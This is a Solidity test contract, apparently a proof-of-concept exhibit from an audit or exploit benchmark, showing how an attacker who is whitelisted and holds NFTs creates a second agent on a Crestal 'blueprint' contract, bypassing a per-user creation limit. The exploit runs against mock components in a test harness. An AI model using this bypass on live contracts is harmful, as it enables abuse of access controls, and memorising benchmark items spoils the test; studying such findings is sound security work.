// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L03_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker;

    bytes32 private constant PROJECT1 = keccak256("project-1");
    bytes32 private constant PROJECT2 = keccak256("project-2");
    string private constant PROPOSAL = "base64-proposal";
    string private constant SERVER = "https://app.crestal.network";

    function _setup() private {
        attacker = address(0xB0B);
        _attacker(attacker);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        address[] memory wl = new address[](1);
        wl[0] = attacker;
        blueprint.setWhitelistAddresses(wl);
    }

    function _firstWhitelistAgent() private {
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(PROJECT1, PROPOSAL, address(0), SERVER, 1);
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist status not Pickup");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();
        _firstWhitelistAgent();

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJECT2,
            PROPOSAL,
            address(0),
            SERVER,
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getLatestUserProjectID(attacker), PROJECT2, "second agent not created");
    }
}
